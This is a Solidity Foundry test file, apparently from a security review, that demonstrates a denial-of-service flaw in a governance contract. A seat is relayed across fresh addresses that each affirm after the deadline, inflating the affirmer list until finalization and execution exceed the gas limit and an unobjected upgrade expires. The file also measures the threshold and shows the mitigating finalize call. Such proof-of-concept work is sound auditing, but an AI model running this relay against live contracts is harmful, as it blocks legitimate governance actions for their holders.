// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {BookBase} from "./BookBase.sol";
import {Chelek} from "../src/Chelek.sol";

/// VULN K2-I1. The affirmer relay after the deadline. An objection is
/// refused from the deadline second on, but an affirmation is taken while
/// the proposal is pending, that is until someone finalizes or executes it,
/// and passage walks every affirmer. A holder that missed the window, or
/// waited it out, passes one seat down a line of fresh addresses, each
/// affirming once, until neither `finalize` nor `executeProposal` fits a
/// transaction: a structural proposal that passed its window unobjected then
/// dies at its expiry. One `finalize` at the deadline second closes the way.
contract VulnK2Relay is BookBase {
    uint256 internal constant PROPOSALS_SLOT = 64;
    uint256 internal constant PROPOSAL_SLOTS = 13;
    uint256 internal constant AFFIRMERS_MEMBER = 11;
    uint256 internal constant CAP = 1 << 24;
    uint256 internal constant ROOM = CAP - 21_000 - 36 * 16;

    function setUp() public {
        setUpBook();
    }

    /// The vessel's last act of the standard's document §8: aim the pointer.
    function _upgrade() internal returns (uint256 id) {
        id = post(co, A, oneCall(address(co), abi.encodeCall(Chelek.setSuccessor, (address(0xBEEF)))));
        affirmMajority(id); // A and B, 16 of 20
    }

    function _append(uint256 pid, uint256 k) internal {
        uint256 lenSlot = uint256(keccak256(abi.encode(PROPOSALS_SLOT))) + pid * PROPOSAL_SLOTS + AFFIRMERS_MEMBER;
        uint256 len = uint256(vm.load(address(co), bytes32(lenSlot)));
        uint256 data = uint256(keccak256(abi.encode(lenSlot)));
        for (uint256 i = 0; i < k; i++) {
            address a = address(uint160(uint256(keccak256(abi.encode("k2 relay", i)))));
            vm.store(address(co), bytes32(data + len + i), bytes32(uint256(uint160(a))));
        }
        vm.store(address(co), bytes32(lenSlot), bytes32(len + k));
    }

    function _cool() internal {
        vm.cool(address(co));
        vm.cool(address(logic));
        vm.cool(address(tok));
    }

    function _fits(bytes memory call) internal returns (bool ok) {
        _cool();
        (ok,) = address(co).call{gas: ROOM}(call);
    }

    /// The relay itself, run after the deadline: C's seat passes along
    /// twenty fresh addresses, each affirming. Every step is taken; the
    /// objection of the same holder is refused.
    function test_k2_i1_theRelayRunsAfterTheDeadline() public {
        uint256 id = _upgrade();
        warpPast(co, id);
        vm.prank(C);
        vm.expectRevert(Chelek.AfterDeadline.selector);
        co.object(id);
        address cur = C;
        uint256 g;
        for (uint256 i = 0; i < 20; i++) {
            address nxt = address(uint160(0xA5500 + i));
            uint256 g0 = gasleft();
            vm.prank(cur);
            co.transferSeats(nxt, 1);
            vm.prank(nxt);
            co.affirm(id);
            g += g0 - gasleft();
            cur = nxt;
        }
        assertEq(co.affirmersOf(id).length, 22);
        emit log_named_uint("gas of one relay step (transfer and affirm, in-test)", g / 20);
        // still passes at twenty-two affirmers
        assertTrue(_fits(abi.encodeCall(Chelek.finalize, (id))));
    }

    /// At about 3,500 affirmers neither the finalization nor the execution
    /// fits; the proposal, which nobody objected to inside its window, ends
    /// at its expiry unexecuted.
    function test_k2_i1_pastTheThreshold_theUnobjectedUpgradeDies() public {
        uint256 id = _upgrade();
        warpPast(co, id);
        uint256 snap = vm.snapshotState();
        assertTrue(_fits(abi.encodeCall(Chelek.finalize, (id))), "finalizes as it stands");
        vm.revertToState(snap);
        _append(id, 4000);
        assertFalse(_fits(abi.encodeCall(Chelek.finalize, (id))), "finalize no longer fits");
        assertFalse(_fits(abi.encodeCall(Chelek.executeProposal, (id))), "nor the execution");
        (,,,, uint256 expiry,,,,,,) = co.proposalOf(id);
        vm.warp(expiry + 1);
        vm.expectRevert(Chelek.AfterExpiry.selector);
        co.executeProposal(id);
        assertEq(co.successor(), address(0));
    }

    /// The least count that keeps `finalize` out of one transaction, by bisection.
    function test_k2_i1_threshold() public {
        uint256 id = _upgrade();
        warpPast(co, id);
        uint256 lo = 0;
        uint256 hi = 6000;
        while (hi - lo > 8) {
            uint256 mid = (lo + hi) / 2;
            uint256 snap = vm.snapshotState();
            _append(id, mid);
            bool ok = _fits(abi.encodeCall(Chelek.finalize, (id)));
            vm.revertToState(snap);
            if (ok) lo = mid;
            else hi = mid;
        }
        emit log_named_uint("affirmers at which finalize stops fitting (about)", hi + 2);
        assertGt(hi, 1000);
        assertLt(hi, 6000);
    }

    /// One finalization at the deadline second, by anyone, closes the way:
    /// a final proposal takes no affirmation.
    function test_k2_i1_contrast_finalizedAtTheDeadline_noRelay() public {
        uint256 id = _upgrade();
        warpPast(co, id);
        co.finalize(id);
        vm.prank(C);
        co.transferSeats(address(0xA5501), 1);
        vm.prank(address(0xA5501));
        vm.expectRevert(Chelek.NotPending.selector);
        co.affirm(id);
        co.executeProposal(id);
        assertEq(co.successor(), address(0xBEEF));
    }
}
